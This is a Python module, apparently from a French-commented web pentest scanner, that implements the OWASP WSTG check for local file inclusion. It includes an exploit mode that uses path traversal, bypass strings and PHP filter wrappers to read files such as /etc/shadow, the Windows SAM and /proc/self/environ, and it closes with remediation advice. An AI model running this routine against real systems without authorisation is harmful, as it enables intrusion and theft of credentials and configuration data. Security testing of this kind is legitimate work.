# modules/inpv/inpv_11_lfi.py
"""
WSTG-INPV-11.1: Testing for Local File Inclusion (LFI)
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
from typing import List, Dict, Optional
import urllib.parse
import base64

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_11_LFI(BaseModule):
    """
    Module de test pour les inclusions de fichiers locaux (LFI)
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Local File Inclusion (LFI)"
        self.wstg_id = "WSTG-INPV-11.1"
        self.description = "Test for local file inclusion vulnerabilities"

        self.payloads = {
        'linux': load_payloads('lfi_linux.txt'),
        'windows': load_payloads('lfi_windows.txt'),
        'php_wrappers': load_payloads('lfi_php_wrappers.txt'),
        'bypass': load_payloads('lfi_bypass.txt')
        }

        self.sensitive_files = {
        'linux': [
        '/etc/passwd',
        '/etc/shadow',
        '/etc/hosts',
        '/etc/apache2/apache2.conf',
        '/etc/nginx/nginx.conf',
        '/var/www/html/config.php',
        '/var/log/apache2/access.log',
        '/var/log/nginx/access.log',
        '/proc/self/environ',
        '/proc/self/cmdline',
        '/proc/version',
        '/etc/issue',
        '/etc/os-release'
        ],
        'windows': [
        'windows\\win.ini',
        'windows\\system32\\drivers\\etc\\hosts',
        'windows\\repair\\SAM',
        'windows\\system32\\config\\SAM',
        'boot.ini',
        'php.ini',
        'web.config',
        'application.config'
        ]
        }

        self.file_signatures = {
        'passwd': 'root:x:0:0:',
        'shadow': 'root:$6$',
        'win.ini': '[fonts]',
        'hosts': '127.0.0.1',
        'php.ini': 'register_globals',
        'apache.conf': 'ServerRoot',
        'nginx.conf': 'server {',
        'environ': 'DOCUMENT_ROOT='
        }

        self.php_wrappers = [
        'php://filter/convert.base64-encode/resource=',
        'php://filter/convert.rot13/resource=',
        'php://filter/string.toupper/resource=',
        'php://filter/string.tolower/resource=',
        'php://filter/string.strip_tags/resource=',
        'php://input',
        'php://memory',
        'php://temp'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des LFI
        """
        self.logger.info(f" Scan LFI sur {self.target}")

        try:
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} paramètres suspects")

            for point in entry_points:
                await self._test_lfi(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Lecture de fichiers sensibles
        """
        self.logger.info(f" Exploitation LFI sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            os_type = await self._detect_os(vuln)
            files_read = await self._read_sensitive_files(vuln, os_type)

            if files_read:
                vuln.confirmed = True
                vuln.severity = Severity.CRITICAL
                vuln.cvss = 8.5
                vuln.os_type = os_type
                vuln.extracted_files = files_read
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

        return confirmed

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les paramètres suspects (file, path, etc.)
        """
        entry_points = []

        file_keywords = [
        'file', 'path', 'doc', 'document', 'folder', 'root', 'load',
        'read', 'page', 'include', 'require', 'open', 'dir', 'directory',
        'lang', 'language', 'template', 'style', 'theme', 'view', 'content',
        'menu', 'module', 'controller', 'action', 'func', 'callback',
        'pg', 'php', 'inc', 'conf', 'config', 'setting', 'data'
        ]

        if '?' in self.target:
            base, query = self.target.split('?', 1)
            params = query.split('&')

            for param in params:
                if '=' in param:
                    name, value = param.split('=', 1)
                    if any(keyword in name.lower() for keyword in file_keywords):
                        entry_points.append({
                        'url': base,
                        'method': 'GET',
                        'parameter': name,
                        'original_value': value,
                        'type': 'url'
                        })

        try:
            response, status, headers = await self.http.get(self.target)
            forms = self._extract_forms(response)

            for form in forms:
                for field in form['fields']:
                    field_name = field['name'].lower()
                    if any(keyword in field_name for keyword in file_keywords):
                        entry_points.append({
                        'url': form['action'],
                        'method': form['method'],
                        'parameter': field['name'],
                        'type': 'form',
                        'form_data': form
                        })

        except Exception as e:
            self.logger.debug(f"Erreur crawling: {e}")

        return entry_points

    async def _test_lfi(self, point: Dict):
        """
        Teste un point d'entrée pour LFI
        """
        url = point['url']
        param = point['parameter']
        method = point.get('method', 'GET')

        test_cases = []

        for payload in self.payloads['linux'][:10]:
            test_cases.append(('linux', payload))

        for wrapper in self.php_wrappers:
            test_cases.append(('php_wrapper', f"{wrapper}../../../etc/passwd"))

        for payload in self.payloads['bypass'][:10]:
            test_cases.append(('bypass', payload))

        for test_type, payload in test_cases:
            try:
                encoded_payload = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    separator = '&' if '?' in url else '?'
                    test_url = f"{url}{separator}{param}={encoded_payload}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    data = {param: payload}
                    response, status, headers = await self.http.post(url, data=data)

                file_detected, file_type = self._is_file_included(response)

                if file_detected:
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                    name="Local File Inclusion (LFI)",
                    description=f"Parameter '{param}' allows reading local files",
                    severity=Severity.HIGH,
                    cvss=7.5,
                    url=url,
                    parameter=param,
                    method=method,
                    payload=payload,
                    test_type=test_type,
                    file_type=file_type,
                    evidence=self._extract_file_content(response, file_type),
                    solution=self._get_solution(),
                    references=[
                    "https://owasp.org/www-community/attacks/Path_Traversal",
                    "https://portswigger.net/web-security/file-path-traversal"
                    ]
                    )
                    self.vulnerabilities.append(vuln)
                    break

            except Exception:
                continue

    def _is_file_included(self, response: str) -> tuple:
        """
        Vérifie si un fichier a été inclus
        """
        for file_type, signature in self.file_signatures.items():
            if signature in response:
                return True, file_type

        base64_pattern = r'^[A-Za-z0-9+/]+=*$'
        lines = response.strip().split('\n')
        for line in lines[:5]:
            if re.match(base64_pattern, line.strip()) and len(line) > 50:
                try:
                    decoded = base64.b64decode(line).decode('utf-8', errors='ignore')
                    if '<?php' in decoded or 'root:x:' in decoded:
                        return True, 'base64'
                except:
                    pass

        return False, None

    async def _detect_os(self, vuln: Vulnerability) -> str:
        """
        Détecte l'OS du serveur
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method

        try:
            encoded = urllib.parse.quote('../../../../etc/passwd')
            if method.upper() == 'GET':
                test_url = f"{url}?{param}={encoded}"
                response, status, headers = await self.http.get(test_url)
            else:
                response, status, headers = await self.http.post(url, data={param: '../../../../etc/passwd'})

            if 'root:x:0:0' in response:
                return 'linux'
        except:
            pass

        try:
            encoded = urllib.parse.quote('..\\..\\..\\windows\\win.ini')
            if method.upper() == 'GET':
                test_url = f"{url}?{param}={encoded}"
                response, status, headers = await self.http.get(test_url)
            else:
                response, status, headers = await self.http.post(url, data={param: '..\\..\\..\\windows\\win.ini'})

            if '[fonts]' in response:
                return 'windows'
        except:
            pass

        return 'unknown'

    async def _read_sensitive_files(self, vuln: Vulnerability, os_type: str) -> Dict:
        """
        Lit des fichiers sensibles
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method
        files_read = {}

        files_to_try = self.sensitive_files.get(os_type, [])

        for file_path in files_to_try:
            try:
                encoded = urllib.parse.quote(file_path)

                if method.upper() == 'GET':
                    test_url = f"{url}?{param}={encoded}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    response, status, headers = await self.http.post(url, data={param: file_path})

                file_detected, _ = self._is_file_included(response)
                if file_detected:
                    files_read[file_path] = response[:500]

            except Exception:
                continue

        return files_read

    def _extract_file_content(self, response: str, file_type: str) -> str:
        """
        Extrait le contenu du fichier
        """
        if file_type == 'base64':
            lines = response.strip().split('\n')
            for line in lines:
                try:
                    decoded = base64.b64decode(line).decode('utf-8', errors='ignore')
                    if len(decoded) > 50:
                        return f"Base64 decoded: {decoded[:200]}"
                except:
                    pass

        lines = response.split('\n')
        content = []
        for line in lines[:10]:
            if line.strip():
                content.append(line.strip())

        return '\n'.join(content)

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                type_match = re.search(r'type=["\'](.*?)["\']', input_html, re.IGNORECASE)

                if name_match:
                    fields.append({
                    'name': name_match.group(1),
                    'type': type_match.group(1) if type_match else 'text'
                    })

            forms.append({
            'action': action_match.group(1) if action_match else self.target,
            'method': method_match.group(1).upper() if method_match else 'GET',
            'fields': fields
            })

        return forms

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        return {
        'title': f"Vérification manuelle LFI sur {vuln.parameter}",
        'steps': [
        f"1. Accédez à: {vuln.url}",
        f"2. Testez: {vuln.parameter}=../../../../etc/passwd",
        "3. Si 'root:x:0:0' apparaît, LFI confirmé",
        "4. Pour Windows: ..\\..\\..\\windows\\win.ini",
        "5. Avec wrappers PHP: php://filter/convert.base64-encode/resource=../../../etc/passwd",
        "6. Contournement: ....//....//....//etc/passwd"
        ],
        'risk': "Lecture de fichiers sensibles, RCE via log poisoning",
        'impact': "Exfiltration de données, compromission du serveur"
        }

    def _get_solution(self) -> str:
        return """
        Pour corriger les LFI:

        1. Validation stricte:
        - Liste blanche des fichiers autorisés
        - Rejeter les caractères '../' et leurs encodages
        - Utiliser basename() pour extraire le nom du fichier

        2. Utiliser des identifiants indirects:
        - Map id -> fichier réel côté serveur
        - Éviter d'utiliser des chemins fournis par l'utilisateur

        3. Restrictions système:
        - open_basedir (PHP)
        - Chrooter l'application
        - Droits minimaux sur les fichiers

        4. Désactiver les wrappers dangereux:
        - allow_url_fopen = Off
        - allow_url_include = Off

        5. WAF/Règles:
        - Bloquer les patterns de traversée
        - Normaliser les chemins avant validation
        """
